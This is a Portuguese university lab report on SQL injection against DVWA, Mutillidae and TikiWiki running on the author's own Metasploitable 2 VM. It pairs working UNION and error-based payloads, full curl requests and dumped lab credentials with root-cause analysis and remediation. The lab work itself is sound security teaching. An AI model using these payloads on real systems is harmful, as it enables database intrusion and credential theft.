# Documentação dos testes de SQL Injection

**Disciplina:** Segurança Computacional — 8º semestre
**Data:** 17/11/2026
**Ambiente:** VM **Kali Linux 2026.3** (Lima / `vz`, `aarch64`) atacando a VM
**Metasploitable 2** (x86, QEMU no macOS)
**Alvo:** `http://192.168.5.2:8081` — a Kali acessa o host macOS pelo gateway `192.168.5.2`;
o QEMU publica a porta 80 da Metasploitable na porta 8081
**Sites testados:** **DVWA**, **Mutillidae** e **TikiWiki** (3 sites distintos)
**Autorização:** laboratório local, alvos intencionalmente vulneráveis pertencentes ao
próprio autor.

---

## 1. Objetivo

Demonstrar a exploração de falhas de **Injeção de SQL** em **três sites vulneráveis
distintos** da VM Metasploitable 2, documentando para cada um: endpoint, payload, resposta
obtida, impacto e medidas corretivas. Complementarmente, registrar as técnicas adicionais
executadas no DVWA local (UNION, sqlmap, boolean-based e time-based) como aprofundamento.

---

## 2. Metodologia

| Etapa | Site | Técnica | Endpoint principal |
|---|---|---|---|
| 1 | **DVWA** | UNION-based | `/dvwa/vulnerabilities/sqli/` (`id`) |
| 2 | **Mutillidae** | UNION-based | `/mutillidae/index.php?page=user-info.php` (`username`) |
| 3 | **TikiWiki** | Error-based / information disclosure | `/tikiwiki/tiki-listpages.php` (`sort_mode`/`find`) |
| Extra | DVWA local | sqlmap, boolean-blind e time-based | `/dvwa/vulnerabilities/sqli_blind/` |
| Extra | DVWA local | SQLi → webshell → RCE | `UNION ... INTO OUTFILE` |

O script `scripts/executar_testes_metasploitable.sh` reproduz os três sites de forma não
interativa (na Kali). O script `scripts/coletar_resultados.sh` roda tudo do macOS e grava
`evidencias/resumo-metasploitable.txt`.

---

## 3. Site 1 — DVWA (UNION-based)

**URL:** `http://192.168.5.2:8081/dvwa/`
**Credenciais:** `admin` / `password` — nível **low**
**Endpoint:** `/dvwa/vulnerabilities/sqli/` — parâmetro `id`

### 3.1 Payload

```sql
1' UNION SELECT user,password FROM users-- -
```

### 3.2 Request (via curl, dentro da Kali)

```bash
# login + cookie security=low (feito pelo script)
curl -s -b "$JAR" -G \
  --data-urlencode "id=1' UNION SELECT user,password FROM users-- -" \
  --data-urlencode 'Submit=Submit' \
  http://192.168.5.2:8081/dvwa/vulnerabilities/sqli/
```

### 3.3 Resultado

A consulta original (`SELECT first_name, last_name FROM users WHERE user_id = '$id'`) foi
encerrada com `'` e recebeu um `UNION SELECT` com **duas colunas**, compatíveis com a
consulta legítima. A aplicação renderizou todas as linhas retornadas:

| First name (user) | Surname (hash MD5) |
|---|---|
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` |
| gordonb | `e99a18c428cb38d5f260853678922e03` |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| pablo | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` |

**Conclusão:** vulnerabilidade confirmada; foi possível ler dados arbitrários do banco.

### 3.4 Causa raiz (código do nível low do DVWA)

```php
$id = $_REQUEST['id'];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
$result = mysqli_query($GLOBALS["___mysqli_ston"], $query);
```

A entrada do usuário é concatenada diretamente na string SQL, sem validação nem
parametrização.

### 3.5 Impacto

- Vazamento de **5 usuários e hashes MD5**.
- Hashes **MD5 sem salt** são triviais de quebrar com wordlist; `admin` e `smithy` usam
  `password`.
- A falha permite ler qualquer tabela a que o usuário do banco tenha acesso.

---

## 4. Site 2 — Mutillidae (UNION-based em `user-info.php`)

**URL:** `http://192.168.5.2:8081/mutillidae/`
**Endpoint:** `index.php?page=user-info.php` — parâmetros `username` e `password`
**Banco/tabela:** `owasp10.accounts`
**Nível de segurança:** 0 (Hosed) — o script envia `security_level=0`

### 4.1 Payload

```sql
' UNION SELECT 1,concat(0x424547494e3a,username,0x3a,password,0x3a454e44),3,4,5
FROM owasp10.accounts-- -
```

- A consulta original tem **5 colunas**; o `UNION` fornece cinco valores.
- A coluna 2 é a exibida como *Username* na página; as colunas 3 e 4 aparecem como
  *Password* e *Signature*.
- `0x424547494e3a` = `BEGIN:` e `0x3a454e44` = `:END`; os marcadores delimitam
  usuário:senha na resposta.

### 4.2 Request (via curl)

```bash
curl -s -b 'security_level=0; showhints=1' -G \
  --data-urlencode 'page=user-info.php' \
  --data-urlencode "username=' UNION SELECT 1,concat(0x424547494e3a,username,0x3a,password,0x3a454e44),3,4,5 FROM owasp10.accounts-- -" \
  --data-urlencode 'password=1234' \
  --data-urlencode 'user-info-php-submit-button=View Account Details' \
  http://192.168.5.2:8081/mutillidae/index.php
```

### 4.3 Resultado

A página devolve as contas da tabela `owasp10.accounts`, com usuário e senha separados por
`:` e delimitados por `BEGIN:` / `:END`. Exemplo de linhas observadas:

```text
admin:adminpass
adrian:adrianpass
john:johnpass
...
```

> Os valores exatos são os capturados em `evidencias/resumo-metasploitable.txt`; a tabela
> `accounts` do Mutillidae inclui usuário, senha, assinatura e `is_admin`.

**Conclusão:** a injeção UNION no campo `username` permite dump da tabela `accounts`,
incluindo credenciais e o campo `is_admin`.

### 4.4 Causa raiz

O código do Mutillidae monta a consulta por concatenação:

```php
$sql = "SELECT * FROM accounts WHERE username='" . $username . "' AND password='" . $password . "'";
```

A entrada não é parametrizada; o `UNION` altera a consulta original.

### 4.5 Impacto

- Vazamento de **credenciais de contas** (incluindo administradores).
- Possibilidade de **login como outro usuário** e acesso a funcionalidades administrativas.
- A mesma falha pode ser usada para ler outras tabelas do banco `owasp10` (por exemplo,
  `credit_cards`).

---

## 5. Site 3 — TikiWiki (error-based em `sort_mode`)

**URL:** `http://192.168.5.2:8081/tikiwiki/`
**Endpoint:** `tiki-listpages.php?find='&search=find&sort_mode=1`
**Vetor:** `sort_mode` / `find` concatenados na cláusula `ORDER BY`

### 5.1 Payload

```text
/tikiwiki/tiki-listpages.php?find=%27&search=find&sort_mode=1
```

Alternativas conhecidas da versão 1.9.x:

```text
/tikiwiki/tiki-listpages.php?offset=0&sort_mode=
/tikiwiki/tiki-lastchanges.php?days=1&offset=0&sort_mode=
/tikiwiki/tiki-list_blogs.php?find=&offset=0&sort_mode=
```

### 5.2 Resultado

A aplicação gera um **erro de SQL** e exibe o stack trace. Na versão antiga do TikiWiki
(1.9.x), o erro inclui a consulta e a **configuração do banco** — usuário e senha do MySQL
(`dbuser`/`dbpass` ou equivalentes). O Metasploit automatiza esse vetor com o módulo
auxiliar:

```text
auxiliary/admin/tikiwiki/tikidblib
```

**Conclusão:** a injeção é **error-based / information disclosure**: em vez de retornar
dados na página, o erro revela credenciais que permitem acesso direto ao banco.

### 5.3 Causa raiz

O parâmetro `sort_mode` é usado para montar o `ORDER BY` sem validação; com
`display_errors` habilitado, o erro do MySQL é exibido ao usuário. A versão do TikiWiki no
Metasploitable 2 é antiga e não recebeu as correções.

### 5.4 Impacto

- **Divulgação de credenciais do banco** (usuário/senha do MySQL).
- Com essas credenciais, um atacante pode se conectar ao MySQL (se acessível) e ler/alterar
  o banco inteiro — incluindo usuários e configurações do TikiWiki.
- O erro também revela caminhos internos e a versão do SGBD, úteis para outros ataques.

---

## 6. Aprofundamento — DVWA local (fallback)

Além dos 3 sites na VM real, o laboratório local da Kali (DVWA em `http://127.0.0.1/dvwa`)
foi usado para aprofundar as técnicas:

| Tentativa | Técnica | Resultado |
|---|---|---|
| 1 | UNION-based manual | 5 usuários e hashes MD5 |
| 2 | sqlmap | Detecção de UNION e time-based; dump completo de `users` |
| 3 | Boolean-based blind | Extração de `admin` caractere a caractere |
| Bônus | Time-based blind | `sqlmap --technique=T` confirma a falha |

Os detalhes estão em `evidencias/testes-sqli.txt` e `evidencias/sqlmap-users-dump.csv`.
O bônus **SQLi → webshell → RCE** está em `DOCUMENTACAO_EXPLOITS.md` §3.

---

## 7. Achados e impacto (consolidado)

1. **Três sites distintos** com falhas de SQL Injection: DVWA, Mutillidae e TikiWiki.
2. **Credenciais em texto/hash fraco:** usuários do DVWA com MD5; contas do Mutillidae com
   senhas em texto claro; credenciais do banco no TikiWiki.
3. **Múltiplas técnicas:** UNION, boolean-blind, time-based e error-based — ou seja, filtros
   simples de palavras-chave não resolvem o problema.
4. **Escopo:** leitura de tabelas arbitrárias, bypass de autenticação e, no caso do
   TikiWiki, acesso direto ao SGBD.
5. **Causa comum:** concatenação de entrada do usuário em SQL, falta de parametrização e
   exposição de erros detalhados.

---

## 8. Medidas corretivas

| Medida | Descrição |
|---|---|
| **Prepared statements** | Usar `mysqli_prepare()` / PDO com placeholders — separa código de dados |
| **Validação de entrada** | Whitelist de tipos; `id` deve ser inteiro; `sort_mode` deve ser um valor conhecido |
| **Menor privilégio** | Conta do banco da aplicação sem `DROP`, `FILE`, `GRANT` |
| **Hash seguro** | Substituir MD5 por `argon2id`/`bcrypt` com salt único por usuário |
| **Não expor erros** | Desabilitar `display_errors` e mensagens detalhadas do SGBD em produção |
| **Atualização** | Atualizar TikiWiki, Mutillidae/DVWA (uso apenas em lab) e demais aplicações |
| **WAF / monitoramento** | Detectar padrões de UNION/SLEEP/erros SQL e registrar tentativas |
| **Testes contínuos** | SAST/DAST e scanners no CI para evitar regressões |

Exemplo de correção (DVWA):

```php
$stmt = mysqli_prepare($conn, "SELECT first_name, last_name FROM users WHERE user_id = ?");
mysqli_stmt_bind_param($stmt, "i", $id);
mysqli_stmt_execute($stmt);
```

---

## 9. Evidências

| Arquivo | Conteúdo |
|---|---|
| `evidencias/resumo-metasploitable.txt` | Saída dos 3 sites + exploit vsftpd, com payloads e resultados |
| `evidencias/exploit-metasploitable-vsftpd.txt` | Sessão do Metasploit contra o vsftpd |
| `evidencias/testes-sqli.txt` | Fallback local: 3 testes + time-based |
| `evidencias/sqlmap-users-dump.csv` | Dump da tabela `users` (fallback local) |
| `evidencias/sqli-rce.txt` | Bônus SQLi → webshell → RCE |

---

## 10. Conclusão

Os **três sites** da VM Metasploitable 2 foram explorados com sucesso:

- **DVWA:** UNION-based, com dump de usuários e hashes.
- **Mutillidae:** UNION-based em `user-info.php`, com dump de contas.
- **TikiWiki:** error-based em `sort_mode`, com vazamento de credenciais do banco.

Os resultados demonstram que uma única falha de concatenação de SQL pode levar desde o
vazamento de credenciais até o acesso direto ao SGBD. As técnicas adicionais no DVWA local
(boolean/time-based e SQLi→RCE) mostram que o impacto pode escalar para execução de
comandos. A correção passa por **prepared statements**, validação de entrada, **menor
privilégio**, hash forte e **não exposição de erros**.
